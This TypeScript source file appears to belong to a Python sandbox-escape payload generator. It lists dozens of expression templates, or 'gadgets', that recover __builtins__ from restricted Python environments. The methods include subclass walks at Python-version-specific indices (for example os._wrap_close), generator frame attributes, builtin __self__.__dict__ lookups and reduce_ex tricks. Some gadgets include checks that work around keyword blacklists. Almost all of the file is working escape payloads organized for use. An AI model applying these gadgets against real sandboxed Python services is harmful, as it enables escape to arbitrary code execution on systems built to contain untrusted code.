import type { Gadget } from '../types';

/**
 * Helper to create a standard subclass walk gadget.
 * Pattern: {base}.__subclasses__()[INDEX].__init__.__globals__['__builtins__']
 */
function makeSubclassWalkGadget(
  index: number,
  priority: number,
  minPython?: string,
  maxPython?: string,
  description?: string,
): Gadget {
  return {
    id: `builtins_subclass_${index}`,
    description: description ?? `subclass walk to index ${index}`,
    produces: 'builtins',
    requires: { base: 'class_obj' },
    template:
      `{base}.__subclasses__()[${index}].__init__.__globals__['__builtins__']`,
    priority,
    minPython,
    maxPython,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  };
}

// ---------------------------------------------------------------------------
// Subclass walk variants — indices span 61 through 230 across Python versions
// ---------------------------------------------------------------------------
// Common target classes by index range (CPython 3.x):
//   61-80   warnings.catch_warnings
//   96-120  FileLoader / IncrementalDecoder
//   127-170 os._wrap_close (most common pyjail target)
//   180-240 _sitebuiltins._Helper / _Printer
const subclassWalkVariants: Gadget[] = [
  // warnings.catch_warnings range
  makeSubclassWalkGadget(61, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 61'),
  makeSubclassWalkGadget(72, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 72'),
  makeSubclassWalkGadget(80, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 80'),

  // Mid-range (FileLoader, IncrementalDecoder)
  makeSubclassWalkGadget(96, 4),
  makeSubclassWalkGadget(107, 4),
  makeSubclassWalkGadget(118, 4, undefined, undefined,
    'subclass walk via FileLoader.get_data at index 118'),

  // os._wrap_close range (primary jailbreak target)
  makeSubclassWalkGadget(128, 3, undefined, '3.7'),
  makeSubclassWalkGadget(133, 3),
  makeSubclassWalkGadget(138, 3, '3.7', '3.10'),
  makeSubclassWalkGadget(142, 3),
  makeSubclassWalkGadget(155, 3, '3.9', '3.10'),
  makeSubclassWalkGadget(158, 3, '3.10', undefined,
    'subclass walk to os._wrap_close at index 158 (Python 3.11)'),
  makeSubclassWalkGadget(160, 3, '3.11', undefined),

  // Upper range (_sitebuiltins, etc.)
  makeSubclassWalkGadget(170, 4),
  makeSubclassWalkGadget(175, 4, undefined, undefined,
    'subclass walk at index 175 (_sitebuiltins range)'),
  makeSubclassWalkGadget(180, 4, undefined, undefined,
    'subclass walk via _sitebuiltins._Helper at index 180'),
  makeSubclassWalkGadget(185, 4),
  makeSubclassWalkGadget(190, 4),
  makeSubclassWalkGadget(195, 4),
  makeSubclassWalkGadget(200, 4),
  makeSubclassWalkGadget(210, 4),
  makeSubclassWalkGadget(220, 4),
  makeSubclassWalkGadget(225, 4),
  makeSubclassWalkGadget(230, 4),
  makeSubclassWalkGadget(240, 4),
];

// ---------------------------------------------------------------------------
// Additional subclass walk variants to expand coverage
// ---------------------------------------------------------------------------
const subclassWalkVariantsExtra: Gadget[] = [
  // warnings.catch_warnings range (more indices)
  makeSubclassWalkGadget(62, 4, undefined, undefined,
    'subclass walk to warnings.catch_warnings at index 62'),
  makeSubclassWalkGadget(65, 4),
  makeSubclassWalkGadget(70, 4),
  makeSubclassWalkGadget(75, 4),

  // Mid-range (FileLoader, IncrementalDecoder)
  makeSubclassWalkGadget(85, 4),
  makeSubclassWalkGadget(90, 4),
  makeSubclassWalkGadget(100, 4),
  makeSubclassWalkGadget(110, 4),
  makeSubclassWalkGadget(115, 4),
  makeSubclassWalkGadget(120, 4),
  makeSubclassWalkGadget(125, 4),

  // os._wrap_close range — more coverage
  makeSubclassWalkGadget(135, 3,
    undefined, undefined,
    'subclass walk to os._wrap_close at index 135'),
  makeSubclassWalkGadget(140, 3),
  makeSubclassWalkGadget(145, 3),
  makeSubclassWalkGadget(150, 3),
  makeSubclassWalkGadget(165, 3, undefined, undefined,
    'subclass walk to os._wrap_close at index 165'),

  // More os._wrap_close range coverage for Python 3.9-3.13
  makeSubclassWalkGadget(130, 3,
    '3.9', '3.10',
    'subclass walk to os._wrap_close at index 130 (Python 3.9-3.10)'),
  makeSubclassWalkGadget(132, 3,
    '3.9', '3.11',
    'subclass walk to os._wrap_close at index 132 (Python 3.9-3.11)'),
  makeSubclassWalkGadget(136, 3,
    '3.10', '3.12',
    'subclass walk to os._wrap_close at index 136 (Python 3.10-3.12)'),
  makeSubclassWalkGadget(146, 3,
    '3.11', '3.13',
    'subclass walk to os._wrap_close at index 146 (Python 3.11-3.13)'),
  makeSubclassWalkGadget(148, 3,
    '3.12', undefined,
    'subclass walk to os._wrap_close at index 148 (Python 3.12+)'),
  makeSubclassWalkGadget(152, 3,
    '3.10', '3.13',
    'subclass walk to os._wrap_close at index 152 (Python 3.10-3.13)'),

  // More catch_warnings / warnings range
  makeSubclassWalkGadget(63, 4,
    undefined, undefined,
    'subclass walk to warnings.catch_warnings at index 63'),
  makeSubclassWalkGadget(68, 4,
    '3.9', '3.11',
    'subclass walk at index 68 (Python 3.9-3.11)'),
  makeSubclassWalkGadget(73, 4,
    '3.10', '3.13',
    'subclass walk at index 73 (Python 3.10-3.13)'),
  makeSubclassWalkGadget(78, 4,
    '3.11', undefined,
    'subclass walk at index 78 (Python 3.11+)'),

  // More _sitebuiltins / upper range
  makeSubclassWalkGadget(183, 4,
    '3.9', '3.12',
    'subclass walk at index 183 (_sitebuiltins range, Python 3.9-3.12)'),
  makeSubclassWalkGadget(188, 4,
    '3.10', '3.13',
    'subclass walk at index 188 (_sitebuiltins range, Python 3.10-3.13)'),
  makeSubclassWalkGadget(192, 4,
    '3.11', undefined,
    'subclass walk at index 192 (_sitebuiltins range, Python 3.11+)'),
  makeSubclassWalkGadget(198, 4,
    '3.9', '3.13',
    'subclass walk at index 198 (_sitebuiltins range, Python 3.9-3.13)'),
  makeSubclassWalkGadget(205, 4,
    '3.10', undefined,
    'subclass walk at index 205 (Python 3.10+)'),
  makeSubclassWalkGadget(215, 4,
    '3.11', '3.13',
    'subclass walk at index 215 (Python 3.11-3.13)'),
];

// ---------------------------------------------------------------------------
// All builtins gadgets
// ---------------------------------------------------------------------------
export const builtinsGadgets: Gadget[] = [
  // === Self-contained (no dependencies) ===

  {
    id: 'builtins_gen_frame',
    description: '(a for a in ()).gi_frame.f_builtins — generator frame builtins',
    produces: 'builtins',
    requires: {},
    template: '(a for a in ()).gi_frame.f_builtins',
    priority: 0,
  },
  {
    id: 'builtins_gen_frame_back',
    description:
      '(a for a in ()).gi_frame.f_back.f_builtins — generator frame back reference',
    produces: 'builtins',
    requires: {},
    template: '(a for a in ()).gi_frame.f_back.f_builtins',
    priority: 4,
  },
  {
    id: 'builtins_gen_async_frame',
    description: '(await _ for _ in ()).ag_frame.f_builtins — async generator frame builtins',
    produces: 'builtins',
    requires: {},
    template: '(await _ for _ in ()).ag_frame.f_builtins',
    priority: 3,
    minPython: '3.9',
  },
  {
    id: 'builtins_id_self',
    description: 'id.__self__.__dict__ — builtins dict via id function',
    produces: 'builtins',
    requires: {},
    template: 'id.__self__.__dict__',
    priority: 0,
  },
  {
    id: 'builtins_print_self',
    description: 'print.__self__.__dict__ — builtins dict via print function',
    produces: 'builtins',
    requires: {},
    template: 'print.__self__.__dict__',
    priority: 1,
  },
  {
    id: 'builtins_len_self',
    description: 'len.__self__.__dict__ — builtins dict via len function',
    produces: 'builtins',
    requires: {},
    template: 'len.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_eval_self',
    description: 'eval.__self__.__dict__ — builtins dict via eval function',
    produces: 'builtins',
    requires: {},
    template: 'eval.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_reduce_ex',
    description:
      '().__reduce_ex__(2)[0].__builtins__ — builtins via tuple reduce_ex',
    produces: 'builtins',
    requires: {},
    template: '().__reduce_ex__(2)[0].__builtins__',
    priority: 3,
  },
  {
    id: 'builtins_reduce_ex_globals',
    description:
      '().__reduce_ex__(2)[0].__init__.__globals__[\'__builtins__\']'
      + ' — builtins via reduce_ex init globals',
    produces: 'builtins',
    requires: {},
    template: '().__reduce_ex__(2)[0].__init__.__globals__[\'__builtins__\']',
    priority: 4,
  },
  {
    id: 'builtins_reduce_ex_list',
    description: '[].__reduce_ex__(2)[0].__builtins__ — builtins via list reduce_ex',
    produces: 'builtins',
    requires: {},
    template: '[].__reduce_ex__(2)[0].__builtins__',
    priority: 5,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
  {
    id: 'builtins_reduce_ex_str',
    description: "''.__reduce_ex__(2)[0].__builtins__ — builtins via string reduce_ex",
    produces: 'builtins',
    requires: {},
    template: "''.__reduce_ex__(2)[0].__builtins__",
    priority: 6,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },

  // === Additional self-contained builtins (no deps) ===
  {
    id: 'builtins_ord_self',
    description: 'ord.__self__.__dict__ — builtins dict via ord function',
    produces: 'builtins',
    requires: {},
    template: 'ord.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_chr_self',
    description: 'chr.__self__.__dict__ — builtins dict via chr function',
    produces: 'builtins',
    requires: {},
    template: 'chr.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_repr_self',
    description: 'repr.__self__.__dict__ — builtins dict via repr function',
    produces: 'builtins',
    requires: {},
    template: 'repr.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_max_self',
    description: 'max.__self__.__dict__ — builtins dict via max function',
    produces: 'builtins',
    requires: {},
    template: 'max.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_abs_self',
    description: 'abs.__self__.__dict__ — builtins dict via abs function',
    produces: 'builtins',
    requires: {},
    template: 'abs.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_hex_self',
    description: 'hex.__self__.__dict__ — builtins dict via hex function',
    produces: 'builtins',
    requires: {},
    template: 'hex.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_oct_self',
    description: 'oct.__self__.__dict__ — builtins dict via oct function',
    produces: 'builtins',
    requires: {},
    template: 'oct.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_min_self',
    description: 'min.__self__.__dict__ — builtins dict via min function',
    produces: 'builtins',
    requires: {},
    template: 'min.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_sum_self',
    description: 'sum.__self__.__dict__ — builtins dict via sum function',
    produces: 'builtins',
    requires: {},
    template: 'sum.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_open_self',
    description: 'open.__self__.__dict__ — builtins dict via open function',
    produces: 'builtins',
    requires: {},
    template: 'open.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_getattr_self',
    description: 'getattr.__self__.__dict__ — builtins dict via getattr function',
    produces: 'builtins',
    requires: {},
    template: 'getattr.__self__.__dict__',
    priority: 3,
  },
  {
    id: 'builtins_type_self',
    description: 'type.__self__.__dict__ — builtins dict via type function',
    produces: 'builtins',
    requires: {},
    template: 'type.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_iter_self',
    description: 'iter.__self__.__dict__ — builtins dict via iter function',
    produces: 'builtins',
    requires: {},
    template: 'iter.__self__.__dict__',
    priority: 4,
  },
  {
    id: 'builtins_all_self',
    description: 'all.__self__.__dict__ — builtins dict via all function',
    produces: 'builtins',
    requires: {},
    template: 'all.__self__.__dict__',
    priority: 5,
  },
  {
    id: 'builtins_any_self',
    description: 'any.__self__.__dict__ — builtins dict via any function',
    produces: 'builtins',
    requires: {},
    template: 'any.__self__.__dict__',
    priority: 5,
  },
  {
    id: 'builtins_callable_self',
    description: 'callable.__self__.__dict__ — builtins dict via callable function',
    produces: 'builtins',
    requires: {},
    template: 'callable.__self__.__dict__',
    priority: 5,
  },

  // === Subclass walk (requires class_obj) ===
  ...subclassWalkVariants,

  // === Additional subclass walk variants ===
  ...subclassWalkVariantsExtra,

  // New version-specific indices for Python 3.12/3.13
  makeSubclassWalkGadget(162, 4, '3.12', '3.13',
    'subclass walk at index 162 (Python 3.12-3.13)'),
  makeSubclassWalkGadget(168, 4, '3.13', undefined,
    'subclass walk at index 168 (Python 3.13+)'),
  makeSubclassWalkGadget(175, 4, '3.12', '3.13',
    'subclass walk at index 175 (Python 3.12-3.13)'),
  makeSubclassWalkGadget(222, 4, '3.13', undefined,
    'subclass walk at index 222 (Python 3.13+)'),
  makeSubclassWalkGadget(228, 4, '3.13', undefined,
    'subclass walk at index 228 (Python 3.13+)'),
  makeSubclassWalkGadget(235, 4, '3.12', '3.13',
    'subclass walk at index 235 (Python 3.12-3.13)'),

  // === type.__subclasses__ (requires type_obj) ===
  {
    id: 'builtins_type_subclasses',
    description:
      '{type}.__subclasses__({type})[0].register.__globals__[\'__builtins__\']'
      + ' — type subclass walk via register',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[0].register.__globals__['__builtins__']",
    priority: 5,
  },
  {
    id: 'builtins_type_subclasses_init',
    description:
      '{type}.__subclasses__({type})[0].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[0].__init__.__globals__['__builtins__']",
    priority: 6,
  },
  {
    id: 'builtins_type_subclasses_last',
    description:
      '{type}.__subclasses__({type})[-1].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via last subclass __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[-1].__init__.__globals__['__builtins__']",
    priority: 6,
  },
  {
    id: 'builtins_type_subclasses_second',
    description:
      '{type}.__subclasses__({type})[1].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via second subclass __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[1].__init__.__globals__['__builtins__']",
    priority: 7,
  },
  {
    id: 'builtins_type_subclasses_third',
    description:
      '{type}.__subclasses__({type})[2].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via third subclass __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[2].__init__.__globals__['__builtins__']",
    priority: 7,
  },
  {
    id: 'builtins_string_formatter',
    description:
      'string.Formatter().get_field(...) — reflection bypassing attribute filters',
    produces: 'builtins',
    requires: {},
    template:
      "string.Formatter().get_field('a.__class__.__base__.__subclasses__', [], {'a': ''})",
    priority: 6,
    check: (limitations) => {
      if (limitations.keywordBlacklist?.includes('__builtins__')) return false;
      return true;
    },
  },
];
